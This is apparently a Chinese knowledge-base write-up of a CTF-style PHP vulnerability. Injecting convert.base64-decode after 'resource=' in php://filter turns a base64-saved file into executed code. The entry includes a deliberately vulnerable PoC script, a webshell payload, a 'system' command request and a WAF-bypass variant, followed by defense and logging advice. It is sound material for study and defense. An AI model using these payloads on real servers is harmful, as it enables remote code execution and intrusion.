---
id: web-php-file-inclusion-php-filter-resource-inject-traversal
title: php://filter/resource= 后接用户输入时用 <过滤器>/../<文件> 路径穿越注入过滤器：base64 落盘再包含解码执行 RCE
type: scenario
domain: web
path: web/php/file-inclusion
technique: php-filter-resource-position-filter-injection
tags:
- php
- php-filter
- file-inclusion
- filter-injection
- path-traversal
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V872
  verified_at: '2026-11-16T19:36:23+08:00'
  notes: 已对照原文与图01核对：题面 include("php://filter/resource=$file") 拼接 ./files/+$_GET[r]，路径穿越 payload convert.base64-decode/../<随机名> 使 convert.base64-decode 被 strtok 注入 readfilters；图01 的 unable to locate filter resource=./files/<名> warning 与原文一致；PoC、base64 落盘再解码执行链均与原文相符。原文未声明受影响版本区间。未在本机复现 PHP 内部 strtok/截断行为（按原文源码分析核对）。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-php-filter-resource-inject-traversal/
draft: false
kb_aliases:
- php://filter resource 后注入过滤器
- php filter strtok 截断缺陷
- convert.base64-decode 路径穿越注入
- EasyFilter
---

## 一句话结论

当应用固定 `php://filter/resource=` 前缀、把用户输入直接拼在 resource 值之后时（如 `include("php://filter/resource=./files/" . $_GET[r])`），提交 `<过滤器名>/../<真实文件名>` 既能让 PHP 按路径规则解析回真实文件，又会因 `php_stream_url_wrap_php()` 在 `/resource=` 位于串首时的截断缺陷，把 `resource=` 之后以 `/` 分隔的每一段都当作过滤器创建并应用，从而把 `convert.base64-decode` 注入读链；配合「写入 base64 内容再包含该文件」的功能，解码后的 PHP 被 include 执行，形成 RCE。

## 原理

`php://filter` 的流包装器解析逻辑位于 php-src `ext/standard/php_fopen_wrapper.c` 的 `php_stream_url_wrap_php()`（文章在 PHP 7.2 源码调试验证）：

1. 进入 `filter/` 分支后，`pathdup` 复制 `filter` 之后的整个字符串（含 resource 部分），`p = strstr(pathdup, "/resource=")` 定位资源段。
2. 先用 `php_stream_open_wrapper(p + 10, ...)` 打开 `/resource=` 之后的全部内容作为底层流（例如 `./files/convert.base64-decode/../d0165506bd`，操作系统路径解析会把 `convert.base64-decode/..` 抵消，实际打开 `./files/d0165506bd`）。
3. 随后执行 `*p = '\0'`，本意是把 resource 段截断，让后续逻辑只处理 resource 之前的过滤器列表；再执行 `p = php_strtok_r(pathdup + 1, "/", &token)`，按 `/` 逐段取出并创建过滤器（`read=`/`write=` 前缀决定方向，无前缀时按流的打开模式默认使用，include 的 `rb` 为读）。
4. 缺陷在于：当 URL 写成 `php://filter/resource=...`、即 `/resource=` 恰好位于 pathdup 串首时，`*p = '\0'` 只把第 1 个字节置零，而 `pathdup + 1` 仍指向完整的 `resource=./files/...`。于是 resource= 之后的全部内容仍被 `/` 切分成「过滤器候选」：`resource=.`、`files`、`convert.base64-decode`、`..`、`d0165506bd`。不存在的过滤器只抛 `Unable to locate filter` warning，真实存在的 `convert.base64-decode` 则被成功创建并追加到 `stream->readfilters`。
5. 危害链：先写文件的功能保存的是 `base64_encode(用户内容)`，直接 include 只会输出/包含 base64 文本，不执行 PHP；注入 `convert.base64-decode` 后，数据流先解码为 `<?php eval($_POST[0]);?>` 再交给 include，PHP 代码被执行。

过滤器列表自身还会按 `|` 再分割，且对每个过滤器名做 `php_url_decode`，所以过滤器段内可用 URL 编码表达特殊字符，也解释了 `|` 串联多过滤器与 URL 编码绕过 WAF 的可行性。

## 触发条件

- 存在 `include`/`require`/`file_get_contents` 等 sink，参数形如 `"php://filter/resource=" . 用户输入`（filter 前缀与 resource 位置固定，用户输入位于 resource= 之后）；
- 用户输入中的 `/` 未被过滤，或可通过编码等方式注入；
- 服务端存在「攻击者可控制内容、但内容需要经过过滤器变换才能变成可执行 PHP」的文件（本例为写入 base64 文本的随机文件名文件；上传、会话、临时文件同理）；
- 该文件可被包含/读取。

## 利用步骤

1. 利用写功能落盘 payload，拿到随机文件名：
   `GET /?action=w&c=<?php eval($_POST[0]);?>` → 返回 `./files/d0165506bd`。
2. 构造注入过滤器的 resource：`r=convert.base64-decode/../d0165506bd`，完整 include 目标为 `php://filter/resource=./files/convert.base64-decode/../d0165506bd`。资源按路径穿越解析回 `./files/d0165506bd`，同时 `convert.base64-decode` 被加入读过滤器链。
3. 页面出现 `unable to locate filter "resource=."`、`"files"`、`"d0165506bd"` 等 warning，说明 resource= 之后的段确实被当作过滤器处理；内容被 base64 解码后 include 执行。
4. 以 POST 参数触发：`0=system('cat /fl*');`。

## PoC

```php
<?php
    ini_set("open_basedir","./");
    if(!isset($_GET['action'])){ highlight_file(__FILE__); die(); }
    if($_GET['action'] == 'w'){
        @mkdir("./files/");
        $content = $_GET['c'];
        $file = bin2hex(random_bytes(5));
        file_put_contents("./files/".$file, base64_encode($content));
        echo "./files/".$file;
    } elseif($_GET['action'] == 'r'){
        $r = $_GET['r'];
        $file = "./files/".$r;
        include("php://filter/resource=$file");
    }
```

```
GET /?action=w&c=<?php eval($_POST[0]);?>            -> ./files/<随机名>
GET /?action=r&r=convert.base64-decode/../<随机名>
POST 0=system('cat /fl*');
```

注意 `?c=` 中的 `<?php ... ?>` 需按实际环境做 URL 编码。

## 变体与关联

- 显式方向前缀同样可用：`read=convert.base64-decode/../<file>`；`|` 可串联多个过滤器（如再拼 `|convert.base64-encode` 观察数据流）。
- 过滤器名可 URL 编码（`php_stream_apply_filter_list` 内对每段执行 `php_url_decode`），可用于绕过对 `convert.base64-decode` 字样的 WAF/黑名单。
- 与「filter 与 resource 之间插入过滤器以打断黑名单子串」不同：本手法把过滤器放在 resource= **之后**，依赖的是 `php_strtok_r(pathdup + 1, ...)` 在 `/resource=` 居首时未真正截断的解析缺陷；与「只校验 resource 值的检查范围绕过」也不同，前者利用拼接位置，后者利用检查对象错位。
- 可进一步与 `convert.iconv` 过滤器链技术组合实现不落盘利用，但本场景已可直接 getshell。

## 检测与防御

- 资源名白名单化：只允许固定格式（如 `[a-f0-9]{10}`）并 `basename`/`realpath` 校验，禁止 `/`、`..` 及任何包装器前缀；
- 不要用字符串拼接构造 `php://filter` 资源；如需限制访问目录，用真实路径前缀校验而非 `open_basedir` 单独兜底；
- 日志告警：`include(): unable to locate filter "resource=..."` 系列 warning 是 resource= 后内容被当作过滤器的强特征，出现即应视为攻击；
- 不要把「用户可控内容 → base64 编码落盘 → include」作为安全模式，攻击者可通过注入解码过滤器还原并执行原始代码。
